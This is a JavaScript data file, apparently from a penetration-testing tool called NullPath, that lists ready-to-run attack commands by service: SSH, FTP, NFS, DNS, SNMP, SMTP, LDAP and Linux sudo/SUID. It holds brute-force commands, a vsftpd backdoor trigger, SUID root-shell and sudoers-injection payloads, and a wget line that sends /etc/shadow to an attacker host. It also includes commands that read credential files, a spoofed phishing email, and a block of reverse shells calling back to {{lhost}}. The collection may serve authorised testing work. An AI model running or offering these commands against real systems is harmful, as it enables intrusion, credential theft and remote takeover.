// ============================================================
// NullPath Command Library — Network Services & Linux
// SSH, FTP, NFS, DNS, SNMP, SMTP, LDAP, Sudo/SUID/GTFOBins
// ============================================================

export const networkCommands = {
  'ssh': {
    reconnaissance: [
      { name: 'Nmap SSH scan', cmd: 'nmap -sV -sC -p 22 {{target}}', desc: 'SSH service detection + host key fingerprint', source: 'nmap-docs' },
      { name: 'Nmap SSH algorithms', cmd: 'nmap --script ssh2-enum-algos -p 22 {{target}}', desc: 'Enumerate supported key exchange, encryption, MAC algorithms', source: 'nmap-docs' },
      { name: 'Nmap SSH auth methods', cmd: 'nmap --script ssh-auth-methods --script-args="ssh.user=root" -p 22 {{target}}', desc: 'Check authentication methods for a user', source: 'nmap-docs' },
      { name: 'SSH audit', cmd: 'ssh-audit {{target}}', desc: 'Comprehensive SSH configuration audit — algorithms, vulnerabilities', source: 'tool-docs' },
      { name: 'Banner grab', cmd: 'nc -vn {{target}} 22', desc: 'Grab SSH banner for version identification', source: 'hacktricks' },
    ],
    enumeration: [
      { name: 'SSH user enumeration (CVE-2018-15473)', cmd: 'python3 ssh_user_enum.py --target {{target}} --username {{user}}', desc: 'OpenSSH < 7.7 user enumeration via timing', source: 'hacktricks', cve: 'CVE-2018-15473' },
      { name: 'MSF SSH user enum', cmd: 'msfconsole -x "use auxiliary/scanner/ssh/ssh_enumusers; set RHOSTS {{target}}; set USER_FILE /usr/share/seclists/Usernames/top-usernames-shortlist.txt; run"', desc: 'Metasploit SSH user enumeration', source: 'exploit-db' },
      { name: 'Check SSH host keys', cmd: 'ssh-keyscan {{target}} 2>/dev/null', desc: 'Retrieve SSH host public keys', source: 'tool-docs' },
    ],
    exploitation: [
      { name: 'Hydra SSH brute', cmd: 'hydra -L /usr/share/seclists/Usernames/top-usernames-shortlist.txt -P /usr/share/wordlists/rockyou.txt {{target}} ssh -t 4', desc: 'SSH brute-force (keep threads low to avoid lockout)', source: 'hacktricks' },
      { name: 'Medusa SSH brute', cmd: 'medusa -h {{target}} -U users.txt -P passwords.txt -M ssh -t 4', desc: 'SSH brute-force via Medusa', source: 'tool-docs' },
      { name: 'SSH with key', cmd: 'ssh -i {{private_key}} {{user}}@{{target}}', desc: 'Login with discovered private key', source: 'hacktricks' },
      { name: 'SSH port forward', cmd: 'ssh -L {{local_port}}:{{internal_host}}:{{internal_port}} {{user}}@{{target}}', desc: 'Local port forwarding through SSH', source: 'hacktricks' },
      { name: 'SSH dynamic SOCKS', cmd: 'ssh -D 9050 {{user}}@{{target}}', desc: 'SOCKS proxy through SSH tunnel', source: 'hacktricks' },
      { name: 'SSH remote forward', cmd: 'ssh -R {{remote_port}}:127.0.0.1:{{local_port}} {{user}}@{{target}}', desc: 'Remote port forwarding', source: 'hacktricks' },
      { name: 'id_rsa permission fix', cmd: 'chmod 600 {{private_key}}', desc: 'Fix SSH key permissions', source: 'hacktricks' },
    ],
  },

  'ftp': {
    reconnaissance: [
      { name: 'Nmap FTP scan', cmd: 'nmap -sV -sC -p 21 {{target}}', desc: 'FTP service detection + anonymous login check', source: 'nmap-docs' },
      { name: 'Nmap FTP scripts', cmd: 'nmap --script ftp-* -p 21 {{target}}', desc: 'All FTP NSE scripts — anon, brute, bounce, syst, vuln', source: 'nmap-docs' },
      { name: 'Banner grab', cmd: 'nc -vn {{target}} 21', desc: 'FTP banner for version identification', source: 'hacktricks' },
    ],
    enumeration: [
      { name: 'Anonymous FTP login', cmd: 'ftp {{target}}\n# User: anonymous\n# Pass: anonymous@', desc: 'Test anonymous FTP access', source: 'hacktricks' },
      { name: 'curl anonymous', cmd: 'curl ftp://anonymous:anonymous@{{target}}/', desc: 'List FTP root via curl', source: 'hacktricks' },
      { name: 'Recursive download', cmd: 'wget -r ftp://anonymous:anonymous@{{target}}/', desc: 'Recursively download all FTP content', source: 'hacktricks' },
      { name: 'FTP binary mode', cmd: 'ftp> binary\nftp> get {{filename}}', desc: 'Download file in binary mode', source: 'hacktricks' },
    ],
    exploitation: [
      { name: 'Hydra FTP brute', cmd: 'hydra -L /usr/share/seclists/Usernames/top-usernames-shortlist.txt -P /usr/share/wordlists/rockyou.txt {{target}} ftp -t 4', desc: 'FTP brute-force', source: 'hacktricks' },
      { name: 'vsftpd 2.3.4 backdoor', cmd: "python3 -c \"import socket;s=socket.socket();s.connect(('{{target}}',21));s.send(b'USER backdoor:)\\r\\n');s.send(b'PASS any\\r\\n');\"", desc: 'Trigger vsftpd 2.3.4 backdoor — opens shell on port 6200', source: 'exploit-db', cve: 'CVE-2011-2523' },
      { name: 'vsftpd backdoor shell', cmd: 'nc {{target}} 6200', desc: 'Connect to backdoor shell after trigger', source: 'exploit-db' },
      { name: 'MSF vsftpd backdoor', cmd: 'msfconsole -x "use exploit/unix/ftp/vsftpd_234_backdoor; set RHOSTS {{target}}; run"', desc: 'Metasploit vsftpd 2.3.4 backdoor', source: 'exploit-db' },
      { name: 'FTP bounce scan', cmd: 'nmap -b anonymous:anonymous@{{target}} {{internal_target}}', desc: 'FTP bounce attack for internal port scanning', source: 'nmap-docs' },
      { name: 'Upload webshell', cmd: 'ftp> put shell.php', desc: 'Upload PHP webshell to FTP dir (if webroot)', source: 'hacktricks' },
    ],
  },

  'nfs': {
    reconnaissance: [
      { name: 'Nmap NFS scan', cmd: 'nmap -sV -sC -p 111,2049 {{target}}', desc: 'NFS service detection', source: 'nmap-docs' },
      { name: 'Nmap NFS scripts', cmd: 'nmap --script nfs-* -p 111 {{target}}', desc: 'All NFS NSE scripts — ls, showmount, statfs', source: 'nmap-docs' },
    ],
    enumeration: [
      { name: 'Show exports', cmd: 'showmount -e {{target}}', desc: 'List NFS exports — shows shares and allowed hosts', source: 'hacktricks' },
      { name: 'Mount share', cmd: 'mkdir /tmp/nfs && mount -t nfs {{target}}:{{share_path}} /tmp/nfs', desc: 'Mount NFS export', source: 'hacktricks' },
      { name: 'Mount no-lock', cmd: 'mount -t nfs -o nolock {{target}}:{{share_path}} /tmp/nfs', desc: 'Mount NFS without file locking', source: 'hacktricks' },
      { name: 'List share contents', cmd: 'ls -la /tmp/nfs/', desc: 'Explore mounted NFS share', source: 'hacktricks' },
      { name: 'Find interesting files', cmd: 'find /tmp/nfs -name "*.conf" -o -name "*.txt" -o -name "id_rsa" -o -name ".bash_history" 2>/dev/null', desc: 'Search for sensitive files on NFS share', source: 'hacktricks' },
    ],
    exploitation: [
      { name: 'no_root_squash exploit', cmd: 'cp /bin/bash /tmp/nfs/rootbash\nchmod +s /tmp/nfs/rootbash\n# On target: /tmp/rootbash -p', desc: 'Create SUID bash via no_root_squash NFS export', source: 'hacktricks' },
      { name: 'SUID C payload', cmd: 'echo \'#include <unistd.h>\\nint main(){setuid(0);setgid(0);system("/bin/bash -p");}\' > /tmp/nfs/suid.c\ngcc /tmp/nfs/suid.c -o /tmp/nfs/suid\nchmod +s /tmp/nfs/suid', desc: 'Compile and deploy SUID binary via NFS', source: 'hacktricks' },
      { name: 'SSH key plant', cmd: 'mkdir -p /tmp/nfs/root/.ssh\necho "{{your_public_key}}" >> /tmp/nfs/root/.ssh/authorized_keys', desc: 'Plant SSH key via no_root_squash NFS', source: 'hacktricks' },
    ],
    configReview: [
      { name: 'exports file', cmd: 'cat /etc/exports', desc: 'NFS exports configuration', source: 'cis-benchmarks' },
      { name: 'Check squash', cmd: "grep -i 'no_root_squash\\|no_all_squash' /etc/exports", desc: 'Check for dangerous squash options', source: 'cis-benchmarks' },
    ],
  },

  'dns': {
    reconnaissance: [
      { name: 'Nmap DNS scan', cmd: 'nmap -sV -sC -p 53 {{target}}', desc: 'DNS service detection', source: 'nmap-docs' },
      { name: 'Nmap DNS scripts', cmd: 'nmap --script dns-* -p 53 {{target}}', desc: 'All DNS NSE scripts', source: 'nmap-docs' },
      { name: 'DNS version', cmd: 'dig @{{target}} version.bind chaos txt', desc: 'Query DNS server version (BIND)', source: 'hacktricks' },
    ],
    enumeration: [
      { name: 'Zone transfer (AXFR)', cmd: 'dig axfr {{domain}} @{{target}}', desc: 'Attempt full DNS zone transfer', source: 'hacktricks' },
      { name: 'Zone transfer (host)', cmd: 'host -l {{domain}} {{target}}', desc: 'Zone transfer via host command', source: 'hacktricks' },
      { name: 'Reverse lookup', cmd: 'dig -x {{ip}} @{{target}}', desc: 'Reverse DNS lookup', source: 'hacktricks' },
      { name: 'Any record query', cmd: 'dig {{domain}} ANY @{{target}}', desc: 'Query all DNS record types', source: 'hacktricks' },
      { name: 'MX records', cmd: 'dig {{domain}} MX @{{target}}', desc: 'Mail exchange records', source: 'hacktricks' },
      { name: 'NS records', cmd: 'dig {{domain}} NS @{{target}}', desc: 'Name server records', source: 'hacktricks' },
      { name: 'TXT records', cmd: 'dig {{domain}} TXT @{{target}}', desc: 'TXT records — may contain SPF, DMARC, verification tokens', source: 'hacktricks' },
      { name: 'SRV records', cmd: 'dig _kerberos._tcp.{{domain}} SRV @{{target}}', desc: 'Service location records — useful for AD', source: 'hacktricks' },
      { name: 'Subdomain brute-force', cmd: 'gobuster dns -d {{domain}} -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -t 50', desc: 'Subdomain enumeration via DNS brute-force', source: 'hacktricks' },
      { name: 'dnsrecon', cmd: 'dnsrecon -d {{domain}} -n {{target}} -a', desc: 'DNS reconnaissance — zone transfer, brute-force, reverse', source: 'tool-docs' },
      { name: 'fierce', cmd: 'fierce --domain {{domain}} --dns-servers {{target}}', desc: 'DNS reconnaissance and subdomain scanner', source: 'tool-docs' },
      { name: 'dnsenum', cmd: 'dnsenum --dnsserver {{target}} {{domain}}', desc: 'DNS enumeration tool', source: 'tool-docs' },
    ],
  },

  'snmp': {
    reconnaissance: [
      { name: 'Nmap SNMP scan', cmd: 'nmap -sU -sV -p 161 {{target}}', desc: 'SNMP UDP service detection', source: 'nmap-docs' },
      { name: 'Nmap SNMP scripts', cmd: 'nmap -sU --script snmp-* -p 161 {{target}}', desc: 'All SNMP NSE scripts', source: 'nmap-docs' },
    ],
    enumeration: [
      { name: 'snmpwalk full', cmd: 'snmpwalk -v2c -c public {{target}}', desc: 'Walk entire SNMP tree with community string "public"', source: 'hacktricks' },
      { name: 'snmpwalk system', cmd: 'snmpwalk -v2c -c public {{target}} 1.3.6.1.2.1.1', desc: 'System information (sysDescr, sysName, sysLocation)', source: 'hacktricks' },
      { name: 'snmpwalk processes', cmd: 'snmpwalk -v2c -c public {{target}} 1.3.6.1.2.1.25.4.2.1.2', desc: 'Running processes (hrSWRunName)', source: 'hacktricks' },
      { name: 'snmpwalk interfaces', cmd: 'snmpwalk -v2c -c public {{target}} 1.3.6.1.2.1.2.2.1', desc: 'Network interfaces', source: 'hacktricks' },
      { name: 'snmpwalk installed SW', cmd: 'snmpwalk -v2c -c public {{target}} 1.3.6.1.2.1.25.6.3.1.2', desc: 'Installed software', source: 'hacktricks' },
      { name: 'snmp-check', cmd: 'snmp-check {{target}} -c public', desc: 'Comprehensive SNMP enumeration tool', source: 'hacktricks' },
      { name: 'onesixtyone brute', cmd: 'onesixtyone {{target}} -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt', desc: 'Brute-force SNMP community strings', source: 'hacktricks' },
      { name: 'Nmap SNMP brute', cmd: 'nmap -sU --script snmp-brute -p 161 {{target}}', desc: 'SNMP community string brute-force via Nmap', source: 'nmap-docs' },
      { name: 'snmpwalk TCP connections', cmd: 'snmpwalk -v2c -c public {{target}} 1.3.6.1.2.1.6.13.1.3', desc: 'TCP connection table (listening ports)', source: 'hacktricks' },
      { name: 'Enumerate users (Windows)', cmd: 'snmpwalk -v2c -c public {{target}} 1.3.6.1.4.1.77.1.2.25', desc: 'Windows user accounts via SNMP', source: 'hacktricks' },
    ],
  },

  'smtp': {
    reconnaissance: [
      { name: 'Nmap SMTP scan', cmd: 'nmap -sV -sC -p 25,465,587 {{target}}', desc: 'SMTP service detection on common ports', source: 'nmap-docs' },
      { name: 'Nmap SMTP scripts', cmd: 'nmap --script smtp-* -p 25 {{target}}', desc: 'All SMTP NSE scripts', source: 'nmap-docs' },
      { name: 'Banner grab', cmd: 'nc -vn {{target}} 25', desc: 'SMTP banner for MTA identification', source: 'hacktricks' },
    ],
    enumeration: [
      { name: 'VRFY user enum', cmd: 'smtp-user-enum -M VRFY -U /usr/share/seclists/Usernames/top-usernames-shortlist.txt -t {{target}}', desc: 'User enumeration via VRFY command', source: 'hacktricks' },
      { name: 'EXPN user enum', cmd: 'smtp-user-enum -M EXPN -U /usr/share/seclists/Usernames/top-usernames-shortlist.txt -t {{target}}', desc: 'User enumeration via EXPN command', source: 'hacktricks' },
      { name: 'RCPT TO enum', cmd: 'smtp-user-enum -M RCPT -U /usr/share/seclists/Usernames/top-usernames-shortlist.txt -t {{target}}', desc: 'User enumeration via RCPT TO', source: 'hacktricks' },
      { name: 'Manual VRFY', cmd: 'telnet {{target}} 25\nVRFY {{username}}', desc: 'Manual VRFY check', source: 'hacktricks' },
      { name: 'Open relay test', cmd: 'telnet {{target}} 25\nHELO test\nMAIL FROM:<test@test.com>\nRCPT TO:<test@external.com>\nDATA\nTest\n.', desc: 'Manual open relay test', source: 'hacktricks' },
      { name: 'Nmap open relay', cmd: 'nmap --script smtp-open-relay -p 25 {{target}}', desc: 'Automated open relay check', source: 'nmap-docs' },
      { name: 'Nmap NTLM info', cmd: 'nmap --script smtp-ntlm-info -p 25,587 {{target}}', desc: 'Extract hostname/domain from NTLM over SMTP', source: 'nmap-docs' },
    ],
    exploitation: [
      { name: 'Send phishing email', cmd: "swaks --to {{victim}}@{{domain}} --from {{spoofed}}@{{domain}} --header 'Subject: Important' --body 'Click here' --server {{target}}", desc: 'Send email via open relay using swaks', source: 'hacktricks' },
      { name: 'Hydra SMTP brute', cmd: 'hydra -L users.txt -P passwords.txt {{target}} smtp -t 4', desc: 'SMTP authentication brute-force', source: 'hacktricks' },
    ],
  },

  'ldap': {
    reconnaissance: [
      { name: 'Nmap LDAP scan', cmd: 'nmap -sV -sC -p 389,636,3268 {{target}}', desc: 'LDAP/LDAPS/GC service detection', source: 'nmap-docs' },
      { name: 'Nmap LDAP scripts', cmd: 'nmap --script ldap-* -p 389 {{target}}', desc: 'All LDAP NSE scripts — rootdse, brute, search', source: 'nmap-docs' },
    ],
    enumeration: [
      { name: 'Anonymous bind test', cmd: 'ldapsearch -x -H ldap://{{target}} -b "" -s base "objectclass=*"', desc: 'Root DSE discovery via anonymous bind', source: 'hacktricks' },
      { name: 'Naming contexts', cmd: 'ldapsearch -x -H ldap://{{target}} -b "" -s base namingContexts', desc: 'Discover domain naming contexts', source: 'hacktricks' },
      { name: 'Full directory dump', cmd: 'ldapsearch -x -H ldap://{{target}} -b "{{base_dn}}" "(objectClass=*)"', desc: 'Dump entire LDAP directory', source: 'hacktricks' },
      { name: 'All users', cmd: 'ldapsearch -x -H ldap://{{target}} -b "{{base_dn}}" "(objectClass=user)" sAMAccountName', desc: 'List all user accounts', source: 'hacktricks' },
      { name: 'All groups', cmd: 'ldapsearch -x -H ldap://{{target}} -b "{{base_dn}}" "(objectClass=group)" cn member', desc: 'List groups and their members', source: 'hacktricks' },
      { name: 'Domain Admins', cmd: 'ldapsearch -x -H ldap://{{target}} -b "{{base_dn}}" "(cn=Domain Admins)" member', desc: 'List Domain Admin group members', source: 'hacktricks' },
      { name: 'Computer objects', cmd: 'ldapsearch -x -H ldap://{{target}} -b "{{base_dn}}" "(objectClass=computer)" cn operatingSystem', desc: 'List computer objects', source: 'hacktricks' },
      { name: 'Authenticated dump', cmd: 'ldapsearch -x -H ldap://{{target}} -D "{{user}}@{{domain}}" -w "{{password}}" -b "{{base_dn}}" "(objectClass=*)"', desc: 'Authenticated LDAP search', source: 'hacktricks' },
      { name: 'ldapdomaindump', cmd: 'ldapdomaindump -u "{{domain}}\\\\{{user}}" -p "{{password}}" {{target}}', desc: 'Full AD dump to HTML/JSON/grep files', source: 'hacktricks' },
      { name: 'windapsearch users', cmd: 'python3 windapsearch.py -d {{domain}} --dc-ip {{target}} -U', desc: 'Enumerate users via LDAP', source: 'hacktricks' },
      { name: 'windapsearch admins', cmd: 'python3 windapsearch.py -d {{domain}} --dc-ip {{target}} --da', desc: 'Enumerate Domain Admins', source: 'hacktricks' },
    ],
  },

  'linux-sudo': {
    reconnaissance: [
      { name: 'sudo version', cmd: 'sudo --version', desc: 'Check sudo version for CVEs', source: 'hacktricks' },
      { name: 'sudo -l', cmd: 'sudo -l', desc: 'List allowed sudo commands for current user', source: 'gtfobins' },
      { name: 'Kernel version', cmd: 'uname -a', desc: 'Kernel version for exploit research', source: 'hacktricks' },
      { name: 'OS info', cmd: 'cat /etc/os-release', desc: 'Operating system identification', source: 'hacktricks' },
    ],
    enumeration: [
      { name: 'Find SUID binaries', cmd: 'find / -perm -u=s -type f 2>/dev/null', desc: 'Find all SUID binaries', source: 'gtfobins' },
      { name: 'Find SGID binaries', cmd: 'find / -perm -g=s -type f 2>/dev/null', desc: 'Find all SGID binaries', source: 'gtfobins' },
      { name: 'Find capabilities', cmd: 'getcap -r / 2>/dev/null', desc: 'Find binaries with Linux capabilities', source: 'gtfobins' },
      { name: 'Find world-writable', cmd: 'find / -writable -type d 2>/dev/null', desc: 'Find world-writable directories', source: 'hacktricks' },
      { name: 'Find writable files', cmd: 'find / -writable -type f 2>/dev/null | grep -v proc', desc: 'Find world-writable files', source: 'hacktricks' },
      { name: 'Crontab analysis', cmd: 'cat /etc/crontab; ls -la /etc/cron.*; crontab -l', desc: 'Review all cron jobs', source: 'hacktricks' },
      { name: 'Find cron scripts', cmd: 'find /etc/cron* /var/spool/cron -type f 2>/dev/null -exec cat {} \\;', desc: 'Read all cron scripts', source: 'hacktricks' },
      { name: 'Writable cron scripts', cmd: 'find /etc/cron* -writable -type f 2>/dev/null', desc: 'Find writable cron scripts', source: 'hacktricks' },
      { name: 'LinPEAS', cmd: 'curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh', desc: 'Automated Linux privilege escalation audit', source: 'hacktricks' },
      { name: 'LinEnum', cmd: './LinEnum.sh -t', desc: 'Linux enumeration script (thorough mode)', source: 'hacktricks' },
      { name: 'pspy process monitor', cmd: './pspy64', desc: 'Monitor processes without root — catches cron jobs', source: 'hacktricks' },
      { name: 'Internal network scan', cmd: 'for i in $(seq 1 254); do (ping -c 1 {{subnet}}.$i | grep "bytes from" &); done', desc: 'Quick internal host discovery', source: 'hacktricks' },
      { name: 'Internal port scan', cmd: 'for port in 21 22 25 53 80 443 445 3306 5432 8080; do (echo > /dev/tcp/{{target}}/$port) 2>/dev/null && echo "$port open"; done', desc: 'Port scan without tools via bash', source: 'hacktricks' },
      { name: 'Readable shadow', cmd: 'cat /etc/shadow 2>/dev/null', desc: 'Attempt to read shadow file', source: 'hacktricks' },
      { name: 'SSH keys', cmd: 'find / -name "id_rsa" -o -name "id_dsa" -o -name "authorized_keys" 2>/dev/null', desc: 'Find SSH keys on the system', source: 'hacktricks' },
      { name: 'History files', cmd: 'cat ~/.bash_history ~/.zsh_history ~/.mysql_history 2>/dev/null', desc: 'Read command history for credentials', source: 'hacktricks' },
      { name: 'Config passwords', cmd: 'grep -rli "password\\|passwd\\|pwd\\|secret\\|key" /etc/ /var/ /opt/ /home/ 2>/dev/null | head -20', desc: 'Search for files containing password strings', source: 'hacktricks' },
      { name: 'Env variables', cmd: 'env', desc: 'Check environment variables for secrets', source: 'hacktricks' },
    ],
    exploitation: [
      // GTFOBins SUDO entries
      { name: 'sudo vim → root', cmd: 'sudo vim -c \'!sh\'', desc: 'GTFOBins: vim sudo shell escape', source: 'gtfobins' },
      { name: 'sudo vi → root', cmd: 'sudo vi -c \'!sh\'', desc: 'GTFOBins: vi sudo shell escape', source: 'gtfobins' },
      { name: 'sudo nano → root', cmd: 'sudo nano\n^R^X\nreset; sh 1>&0 2>&0', desc: 'GTFOBins: nano sudo shell escape', source: 'gtfobins' },
      { name: 'sudo less → root', cmd: 'sudo less /etc/profile\n!/bin/sh', desc: 'GTFOBins: less sudo shell escape', source: 'gtfobins' },
      { name: 'sudo more → root', cmd: 'sudo more /etc/profile\n!/bin/sh', desc: 'GTFOBins: more sudo shell escape (terminal must be smaller than file)', source: 'gtfobins' },
      { name: 'sudo find → root', cmd: "sudo find / -exec /bin/sh \\; -quit", desc: 'GTFOBins: find sudo command exec', source: 'gtfobins' },
      { name: 'sudo awk → root', cmd: "sudo awk 'BEGIN {system(\"/bin/sh\")}'", desc: 'GTFOBins: awk sudo shell', source: 'gtfobins' },
      { name: 'sudo python → root', cmd: "sudo python3 -c 'import os; os.system(\"/bin/sh\")'", desc: 'GTFOBins: python sudo shell', source: 'gtfobins' },
      { name: 'sudo perl → root', cmd: "sudo perl -e 'exec \"/bin/sh\";'", desc: 'GTFOBins: perl sudo shell', source: 'gtfobins' },
      { name: 'sudo ruby → root', cmd: "sudo ruby -e 'exec \"/bin/sh\"'", desc: 'GTFOBins: ruby sudo shell', source: 'gtfobins' },
      { name: 'sudo node → root', cmd: "sudo node -e 'require(\"child_process\").spawn(\"/bin/sh\",{stdio:[0,1,2]})'", desc: 'GTFOBins: node sudo shell', source: 'gtfobins' },
      { name: 'sudo bash → root', cmd: 'sudo bash', desc: 'GTFOBins: direct bash shell', source: 'gtfobins' },
      { name: 'sudo env → root', cmd: 'sudo env /bin/sh', desc: 'GTFOBins: env sudo shell', source: 'gtfobins' },
      { name: 'sudo nmap → root (old)', cmd: 'sudo nmap --interactive\nnmap> !sh', desc: 'GTFOBins: nmap interactive mode (nmap < 5.35)', source: 'gtfobins' },
      { name: 'sudo nmap → root (new)', cmd: "echo 'os.execute(\"/bin/sh\")' > /tmp/shell.nse && sudo nmap --script=/tmp/shell.nse", desc: 'GTFOBins: nmap script execution', source: 'gtfobins' },
      { name: 'sudo tar → root', cmd: 'sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh', desc: 'GTFOBins: tar checkpoint shell', source: 'gtfobins' },
      { name: 'sudo zip → root', cmd: "sudo zip /tmp/x.zip /etc/passwd -T --unzip-command='sh -c /bin/sh'", desc: 'GTFOBins: zip sudo shell', source: 'gtfobins' },
      { name: 'sudo gcc → root', cmd: "sudo gcc -wrapper /bin/sh,-s .", desc: 'GTFOBins: gcc sudo shell', source: 'gtfobins' },
      { name: 'sudo man → root', cmd: "sudo man man\n!/bin/sh", desc: 'GTFOBins: man pager shell escape', source: 'gtfobins' },
      { name: 'sudo ftp → root', cmd: "sudo ftp\n!/bin/sh", desc: 'GTFOBins: ftp sudo shell', source: 'gtfobins' },
      { name: 'sudo socat → root', cmd: "sudo socat stdin exec:/bin/sh", desc: 'GTFOBins: socat sudo shell', source: 'gtfobins' },
      { name: 'sudo tee → root write', cmd: 'echo "{{user}} ALL=(ALL) NOPASSWD: ALL" | sudo tee -a /etc/sudoers', desc: 'GTFOBins: tee add sudoers entry', source: 'gtfobins' },
      { name: 'sudo cp → root', cmd: 'sudo cp /bin/bash /tmp/rootbash && sudo chmod +s /tmp/rootbash && /tmp/rootbash -p', desc: 'GTFOBins: cp + SUID bash', source: 'gtfobins' },
      { name: 'sudo wget → file read', cmd: 'sudo wget --post-file=/etc/shadow {{lhost}}:{{lport}}', desc: 'GTFOBins: wget data exfiltration', source: 'gtfobins' },
      { name: 'sudo curl → file read', cmd: 'sudo curl file:///etc/shadow', desc: 'GTFOBins: curl local file read', source: 'gtfobins' },
      { name: 'sudo dd → file read', cmd: 'sudo dd if=/etc/shadow bs=1', desc: 'GTFOBins: dd file read', source: 'gtfobins' },
      { name: 'sudo git → root', cmd: "sudo git -p help config\n!/bin/sh", desc: 'GTFOBins: git pager shell escape', source: 'gtfobins' },
      { name: 'sudo docker → root', cmd: 'sudo docker run -v /:/mnt --rm -it alpine chroot /mnt sh', desc: 'GTFOBins: docker mount host FS', source: 'gtfobins' },
      { name: 'sudo mysql → root', cmd: "sudo mysql -e '\\! sh'", desc: 'GTFOBins: mysql system command', source: 'gtfobins' },
      { name: 'sudo ssh → root', cmd: "sudo ssh -o ProxyCommand=';sh 0<&2 1>&2' x", desc: 'GTFOBins: ssh ProxyCommand shell', source: 'gtfobins' },
      { name: 'sudo strace → root', cmd: 'sudo strace -o /dev/null /bin/sh', desc: 'GTFOBins: strace shell execution', source: 'gtfobins' },
      { name: 'sudo ltrace → root', cmd: 'sudo ltrace -b -L /bin/sh', desc: 'GTFOBins: ltrace shell execution', source: 'gtfobins' },
      { name: 'sudo tcpdump → root', cmd: "echo '/bin/sh' > /tmp/shell.sh && chmod +x /tmp/shell.sh && sudo tcpdump -ln -i lo -w /dev/null -W 1 -G 1 -z /tmp/shell.sh", desc: 'GTFOBins: tcpdump postrotate command exec', source: 'gtfobins' },
      // SUID entries
      { name: 'SUID bash', cmd: '/bin/bash -p', desc: 'If bash has SUID, -p preserves effective UID', source: 'gtfobins' },
      { name: 'SUID find', cmd: "find / -exec /bin/sh -p \\; -quit", desc: 'SUID find with shell execution', source: 'gtfobins' },
      { name: 'SUID python', cmd: "python3 -c 'import os; os.execl(\"/bin/sh\",\"sh\",\"-p\")'", desc: 'SUID python shell with preserved privileges', source: 'gtfobins' },
      { name: 'SUID nmap (old)', cmd: 'nmap --interactive\nnmap> !sh', desc: 'SUID nmap interactive shell', source: 'gtfobins' },
      // Capabilities
      { name: 'cap_setuid python', cmd: "python3 -c 'import os; os.setuid(0); os.system(\"/bin/sh\")'", desc: 'Python with cap_setuid → escalate to root', source: 'gtfobins' },
      { name: 'cap_setuid perl', cmd: "perl -e 'use POSIX; POSIX::setuid(0); exec \"/bin/sh\";'", desc: 'Perl with cap_setuid → root', source: 'gtfobins' },
      { name: 'cap_dac_override vim', cmd: 'vim /etc/shadow', desc: 'Vim with cap_dac_override → read/write any file', source: 'gtfobins' },
      // Sudo CVEs
      { name: 'CVE-2021-3156 (Baron Samedit)', cmd: 'sudoedit -s Y $(python3 -c "print(A*65536)")', desc: 'Sudo heap overflow — affects sudo versions before 1.9.5p2', source: 'hacktricks', cve: 'CVE-2021-3156' },
      { name: 'CVE-2019-14287 sudo user', cmd: 'sudo -u#-1 /bin/bash', desc: 'Sudo bug allowing bypass of user restrictions', source: 'hacktricks', cve: 'CVE-2019-14287' },
      // Wildcard injection
      { name: 'tar wildcard injection', cmd: 'echo "" > "/path/--checkpoint=1"\necho "" > "/path/--checkpoint-action=exec=sh shell.sh"', desc: 'Wildcard injection in tar — create files that act as arguments', source: 'hacktricks' },
      { name: 'chown wildcard', cmd: 'echo "" > "/path/--reference=/path/controlled_file"', desc: 'Wildcard injection in chown', source: 'hacktricks' },
      // Reverse shells
      { name: 'Bash reverse shell', cmd: 'bash -i >& /dev/tcp/{{lhost}}/{{lport}} 0>&1', desc: 'Bash TCP reverse shell', source: 'payloadsallthethings' },
      { name: 'Python reverse shell', cmd: "python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{{lhost}}\",{{lport}}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'", desc: 'Python reverse shell', source: 'payloadsallthethings' },
      { name: 'Perl reverse shell', cmd: "perl -e 'use Socket;$i=\"{{lhost}}\";$p={{lport}};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");'", desc: 'Perl reverse shell', source: 'payloadsallthethings' },
      { name: 'PHP reverse shell', cmd: "php -r '$sock=fsockopen(\"{{lhost}}\",{{lport}});exec(\"/bin/sh -i <&3 >&3 2>&3\");'", desc: 'PHP reverse shell', source: 'payloadsallthethings' },
      { name: 'Ruby reverse shell', cmd: "ruby -rsocket -e'f=TCPSocket.open(\"{{lhost}}\",{{lport}}).to_i;exec sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",f,f,f)'", desc: 'Ruby reverse shell', source: 'payloadsallthethings' },
      { name: 'Netcat reverse shell', cmd: 'nc -e /bin/sh {{lhost}} {{lport}}', desc: 'Netcat with -e flag', source: 'payloadsallthethings' },
      { name: 'Netcat mkfifo', cmd: 'rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc {{lhost}} {{lport}} > /tmp/f', desc: 'Netcat reverse shell without -e', source: 'payloadsallthethings' },
      { name: 'Socat reverse shell', cmd: 'socat TCP:{{lhost}}:{{lport}} EXEC:/bin/sh', desc: 'Socat reverse shell', source: 'payloadsallthethings' },
      { name: 'Socat listener (TTY)', cmd: 'socat file:`tty`,raw,echo=0 TCP-L:{{lport}}', desc: 'Socat listener with full TTY', source: 'payloadsallthethings' },
      { name: 'Socat reverse (TTY)', cmd: 'socat TCP:{{lhost}}:{{lport}} EXEC:/bin/bash,pty,stderr,setsid,sigint,sane', desc: 'Socat reverse shell with TTY', source: 'payloadsallthethings' },
      { name: 'Shell upgrade - PTY', cmd: "python3 -c 'import pty;pty.spawn(\"/bin/bash\")'\nCtrl-Z\nstty raw -echo; fg\nexport TERM=xterm", desc: 'Upgrade simple shell to interactive PTY', source: 'hacktricks' },
    ],
  },
};
